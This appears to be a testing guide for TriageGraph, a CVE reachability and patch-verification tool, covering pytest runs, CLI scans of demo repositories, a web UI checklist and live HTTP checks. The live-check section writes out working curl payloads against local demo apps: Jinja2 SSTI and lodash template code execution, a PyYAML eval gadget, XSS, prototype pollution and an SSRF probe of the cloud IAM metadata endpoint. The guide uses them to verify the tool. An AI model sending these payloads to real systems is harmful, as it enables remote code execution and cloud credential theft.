# TriageGraph Testing Guide

Complete guide for running automated unit/integration tests, CLI & CI/CD gate checks, Web Workbench UI verification, and live HTTP endpoint verification against the demo repositories.

---

## 1. Prerequisites & Setup

1. **Python 3.11+ virtual environment (`.venv`):**
   ```bash
   # Linux / macOS
   .venv/bin/python --version
   # Windows PowerShell
   .\.venv\Scripts\python.exe --version
   ```
2. **Frontend dependencies & production bundle** *(required for TypeScript/JS AST analysis and the SPA route test `GET /`)*:
   ```bash
   cd frontend
   npm ci
   npm run build
   cd ..
   ```
3. **Optional Gemini 4 Hydrogen API key (`.env`):**
   * Place `GEMINI_API_KEY="your-key"` in `.env` at the repository root.
   * TriageGraph auto-loads `.env` in `triagegraph serve` and `triagegraph scan`, and **skips** auto-loading `.env` when running under `pytest` (`PYTEST_CURRENT_TEST`) so automated tests remain fast, offline, and deterministic.
4. **Ensure demo repositories are in their clean baseline state** before running baseline assertions:
   ```bash
   git checkout -- demo_repos/
   ```

---

## 2. Automated Test Suite (`pytest` + Frontend Build)

### Run the Full Test Suite (17 Tests)
```bash
# Linux / macOS
.venv/bin/pytest -v

# Windows PowerShell
.\.venv\Scripts\pytest.exe -v
```

### Test Modules Coverage
| Test File | What It Verifies |
|---|---|
| `tests/test_api_and_cli.py` | `test_every_ui_button_and_api_workflow`, `test_cli_all_formats_and_gate_exit_codes`, `test_save_file_and_file_overrides_persistence` (SPA bundle, scan, source viewer, auto-patch, sandbox verify, env drift, Copilot, custom snippets, exports, PR gate, CLI exit codes, `POST /api/files/save`, and `file_overrides`). |
| `tests/test_polyglot_and_features.py` | `test_go_and_rust_demo_repo_reachability_and_patching`, `test_java_log4shell_and_config_drift`, `test_remediation_json_exporter_and_cli`, `test_scan_repo_url_rejects_non_http_schemes` (Go/Java/Rust AST + Z3 + patching, Log4Shell + Config Drift, `remediation-json`, Git URL validation). |
| `tests/test_z3_engine.py` | `test_finpay_baseline_verdicts_and_proofs`, `test_config_drift_flips_mitigated_to_reachable`, `test_cloudops_gateway_scan` (Z3 SAT witnesses, UNSAT cores, NO_PATH, Config Drift). |
| `tests/test_patch_verifier.py` | `test_auto_patch_and_verify_python_jinja2`, `test_auto_patch_and_verify_typescript_lodash_template`, `test_noop_patch_honestly_fails_z3_verification`. |
| `tests/test_python_ast.py` | `test_finpay_python_entrypoints_and_non_prod_exclusion`, `test_python_early_return_guard_and_arg_facts`. |
| `tests/test_js_ast.py` | `test_typescript_express_routes_and_guards` (TypeScript Compiler API bridge via `js_ast_helper.mjs`). |
| `tests/test_exporters.py` | `test_openvex_and_sarif_schemas` (OpenVEX v0.2.0, SARIF 2.1.0, Markdown). |

### Frontend Type-Check & Build Verification
```bash
cd frontend && npm run build && cd ..
```
Verifies `tsc -b` type-checking and `vite build` output into `frontend/dist/`.

---

## 3. CLI & Export Testing Across All 4 Demo Repositories

Replace `.venv/bin/python` with `.\.venv\Scripts\python.exe` on Windows PowerShell.

### A. Baseline Scans & Expected Verdicts
1. **`finpay_core` (Python FastAPI + TypeScript Express):**
   ```bash
   .venv/bin/python -m triagegraph.cli scan ./demo_repos/finpay_core --no-gemini
   ```
   * **Expected:** `10` CVEs total — `2` `REACHABLE` (`CVE-2024-34064` Jinja2, `CVE-2021-23337` Lodash.template), `4` `MITIGATED`, `4` `UNREACHABLE` (`80.0%` noise reduction).

2. **`cloudops_gateway` (Python FastAPI):**
   ```bash
   .venv/bin/python -m triagegraph.cli scan ./demo_repos/cloudops_gateway --no-gemini
   ```
   * **Expected:** `4` CVEs total — `CVE-2020-14343` (`REACHABLE`), `CVE-2024-35195` (`MITIGATED`), `CVE-2024-34069` & `CVE-2023-45803` (`UNREACHABLE`).

3. **`payments_go_service` (Go Gin + Rust):**
   ```bash
   .venv/bin/python -m triagegraph.cli scan ./demo_repos/payments_go_service --no-gemini
   ```
   * **Expected:** `5` CVEs total — `CVE-2022-28948` (`gopkg.in/yaml.v2`, `REACHABLE`), `CVE-2022-24713` (`regex`, `REACHABLE`), `CVE-2020-26160` (`jwt-go`, `MITIGATED`), `CVE-2023-29401` (`gin`, `UNREACHABLE`), `CVE-2023-26964` (`hyper`, `UNREACHABLE`). Threat Level: **`HIGH`**.

4. **`enterprise_java_portal` (Java Spring Boot Maven):**
   ```bash
   .venv/bin/python -m triagegraph.cli scan ./demo_repos/enterprise_java_portal --no-gemini
   ```
   * **Expected:** `3` CVEs total — `CVE-2021-44228` (Log4Shell `log4j-core`, `REACHABLE`), `CVE-2019-12384` (`jackson-databind`, `MITIGATED`), `CVE-2022-22965` (`spring-webmvc`, `UNREACHABLE`). Threat Level: **`CRITICAL`**.

### B. Config Drift CLI Tests
```bash
# Flips CVE-2020-14343 and CVE-2024-35195 in finpay_core to REACHABLE
.venv/bin/python -m triagegraph.cli scan ./demo_repos/finpay_core --env ENABLE_LEGACY_YAML_IMPORT=true --env DISABLE_SSRF_GUARD=true --no-gemini

# Flips Jackson CVE-2019-12384 to REACHABLE and mitigates Log4Shell via LOG4J_FORMAT_MSG_NO_LOOKUPS=true
.venv/bin/python -m triagegraph.cli scan ./demo_repos/enterprise_java_portal --env ENABLE_LEGACY_JACKSON=true --env LOG4J_FORMAT_MSG_NO_LOOKUPS=true --no-gemini
```

### C. Compliance & Remediation Exports + CI Gate Exit Codes
```bash
# Should exit with code 2 because reachable CVEs exist
.venv/bin/python -m triagegraph.cli scan ./demo_repos/finpay_core --fail-on-reachable --no-gemini

# Export all supported formats
.venv/bin/python -m triagegraph.cli scan ./demo_repos/enterprise_java_portal --format remediation-json --out remediation.json --no-gemini
.venv/bin/python -m triagegraph.cli scan ./demo_repos/finpay_core --format openvex --out triagegraph.vex.json --no-gemini
.venv/bin/python -m triagegraph.cli scan ./demo_repos/finpay_core --format sarif --out triagegraph.sarif --no-gemini
.venv/bin/python -m triagegraph.cli scan ./demo_repos/finpay_core --format markdown --out triagegraph-summary.md --no-gemini
```

---

## 4. Web Workbench UI End-to-End Checklist

Start the server:
```bash
.venv/bin/python -m triagegraph.cli serve --host 127.0.0.1 --port 8000
```
Open **http://127.0.0.1:8000** and walk through:

1. **Header & Threat Level Gauge:**
   * Switch between all 4 targets (`finpay_core`, `cloudops_gateway`, `payments_go_service`, `enterprise_java_portal`).
   * Confirm the live Threat Level badge (`CRITICAL` / `HIGH` + `/100` score) and Gemini status badge (`gemini-4-hydrogen` when `.env` is configured) update per target.
2. **Call Graph & Code (`Call Graph & Code` tab):**
   * Toggle between **Active CVE** and **Full Repo**.
   * Click entrypoint, service, and sink nodes to highlight the path and load the exact file & line in the inline source viewer.
3. **Z3 Proof & Benign Verification Probes (`Z3 Proof & PoC` tab):**
   * Inspect SAT witnesses (`REACHABLE`), UNSAT cores (`MITIGATED`), and expand the collapsible **SMT-LIB2 Formal Proof Script**.
   * Toggle **Bash / PowerShell** on the **Security Verification Probe** and check the **Security Impact** summary.
4. **Auto-Fix, Persistent Save & Re-Verify (`Auto-Fix & Verify` tab):**
   * Select a `REACHABLE` CVE, click **Synthesize & Verify Patch**, and confirm `BEFORE: REACHABLE (SAT) → AFTER: MITIGATED (UNSAT)`.
   * Confirm the left queue, funnel metrics, Call Graph edges, and Threat Level badge update immediately.
   * Switch to the next CVE and back—confirm the fix state and patched code remain intact.
   * Click **Save Changes** to persist to disk, then click header **Re-Verify**—confirm the updated code remains `MITIGATED`/`UNREACHABLE`.
   * *(After testing on demo repos, restore them with `git checkout -- demo_repos/`.)*
5. **What-If Config Drift (`What-If Config Drift` tab):**
   * On `finpay_core`, toggle `ENABLE_LEGACY_YAML_IMPORT` or `DISABLE_SSRF_GUARD` to `true` and observe `Live Z3 Drift Analysis` flip `MITIGATED → REACHABLE` and raise the Threat Level.
   * On `enterprise_java_portal`, toggle `LOG4J_FORMAT_MSG_NO_LOOKUPS` to `true` (`CVE-2021-44228` flips `REACHABLE → MITIGATED`) and `ENABLE_LEGACY_JACKSON` to `true` (`CVE-2019-12384` flips `MITIGATED → REACHABLE`).
   * Click **Reset to Baseline prod.env** to restore defaults.
6. **PR Merge Gate (`PR Merge Gate` tab):**
   * Run the regression preset (`PR #418`) -> verify `MERGE BLOCKED (exit 2)`.
   * Run the security fix preset (`PR #419`) -> verify `MERGE APPROVED (exit 0)` with `0` reachable CVEs.
7. **Scan Repo / URL Modal (`Scan Repo / URL` button):**
   * **Public Git Repository (URL):** Enter a public `https://github.com/owner/repo` URL and click **Clone & Run Formal Scan**.
   * **Local Filesystem:** Enter an absolute local directory path.
   * **Inline Code + CVE Sandbox:** Test Python, TypeScript, Go, Java, or Rust starter templates.
8. **Export Modal (`Export` button):**
   * Preview and download **Fix Plan JSON** (`triagegraph-remediation.json`), **OpenVEX v0.2.0**, **SARIF 2.1.0**, **PR Audit Markdown**, and **GitHub Actions Gate**.
9. **Security Copilot (Right Panel):**
   * Ask *"Why is CVE-2024-34064 REACHABLE?"* or *"Which CVEs are safe to suppress for SOC2?"* and verify grounded citations.

---

## 5. Live HTTP Verification Against `finpay_core`

### A. Python FastAPI (`app/main.py` on Port `8080`)
Install `jinja2` in an isolated test environment (or inside `demo_repos/finpay_core/.venv`) and start `uvicorn` with `--reload`:
```bash
cd demo_repos/finpay_core
uvicorn app.main:app --host 127.0.0.1 --port 8080 --reload
```

In a second terminal (**Bash**; on Windows PowerShell use `curl.exe` with the PowerShell commands shown in the UI's **Z3 Proof & PoC** tab):
```bash
# 1. CVE-2024-34064 (REACHABLE before fix): executes XSS <script> + server command (whoami) via Jinja2 SSTI
curl -s -G -X POST "http://127.0.0.1:8080/api/v1/invoices/preview" \
  --data-urlencode 'template_str=<script>alert(document.cookie)</script> RCE={{ cycler.__init__.__globals__.os.popen('\''whoami'\'').read().strip() }}' \
  --data-urlencode 'customer_name=Alice'

# 2. CVE-2020-14343 (MITIGATED by default prod.env): returns HTTP 403; when ENABLE_LEGACY_YAML_IMPORT=true on PyYAML <=5.3.1 executes CVE-2020-14343 RCE gadget
curl -i -G -X POST "http://127.0.0.1:8080/api/v1/partners/legacy-import" \
  --data-urlencode 'raw_yaml=kind: !!python/object/new:tuple [!!python/object/new:map [!!python/name:eval , ["__import__('\''os'\'').popen('\''whoami'\'').read().strip()"]]]'

# 3. CVE-2024-35195 (MITIGATED by SSRF guard): returns HTTP 400 blocking AWS/cloud IAM credential metadata SSRF
curl -i -X POST "http://127.0.0.1:8080/api/v1/webhooks/dispatch?target_url=http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
  -H "Content-Type: application/json" \
  -d '{"event":"ssrf-iam-probe"}'
```
* **Re-Verify After Fixing:** After clicking **Synthesize & Verify Patch** → **Save Changes** for `CVE-2024-34064` in the Web UI, `--reload` reloads `app/invoice_service.py`. Re-running command #1 now blocks `<script>` and `cycler.__init__.__globals__` (returning HTTP 500 `ValueError` instead of executing OS commands via SSTI), while `template_str="Hello {{ customer_name }}"` with `customer_name="<b>Alice</b>"` safely escapes to `Hello &lt;b&gt;Alice&lt;/b&gt;`.

### B. TypeScript Express (`gateway/server.ts` on Port `3001`)
```bash
cd demo_repos/finpay_core
npm install
npx --yes tsx -e "const app = require('./gateway/server.ts').default; app.listen(3001, () => console.log('Express on 3001'));"
```
```bash
# 1. CVE-2021-23337 (REACHABLE before fix): executes OS command (whoami) via _.template()
curl -s -X POST "http://127.0.0.1:3001/gateway/reports/compile" \
  -H "Content-Type: application/json" \
  -d '{"layout":"RCE=<%= (global.process.getBuiltinModule ? global.process.getBuiltinModule('\''child_process'\'') : global.process.mainModule.require('\''child_process'\'')).execSync('\''whoami'\'').toString().trim() %>","tenant":"demo"}'

# 2. CVE-2020-8203 (MITIGATED by hasDangerousKeys): returns HTTP 400 blocking Prototype Pollution
curl -i -X POST "http://127.0.0.1:3001/gateway/config/merge" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"isAdmin":true,"polluted":"cve-2020-8203"}}'
```
* **Re-Verify After Fixing:** After saving the fix for `CVE-2021-23337` and restarting the `tsx` process, re-running command #1 returns HTTP `400` (`Unsafe template rejected`) instead of executing `whoami`.

---

## 6. Troubleshooting
* **Windows PowerShell `curl` alias:** PowerShell aliases `curl` to `Invoke-WebRequest`. Always use `curl.exe` or switch the PoC shell toggle in the UI to **PowerShell**.
* **Baseline `pytest` fails after saving patches in the UI:** Saving patches inside `demo_repos/` modifies the demo files on disk. Run `git checkout -- demo_repos/` before running `pytest`.
* **JS/TS files return 0 paths:** Ensure `npm ci` has been run inside `frontend/` so `frontend/node_modules/typescript` exists for `js_ast_helper.mjs`.
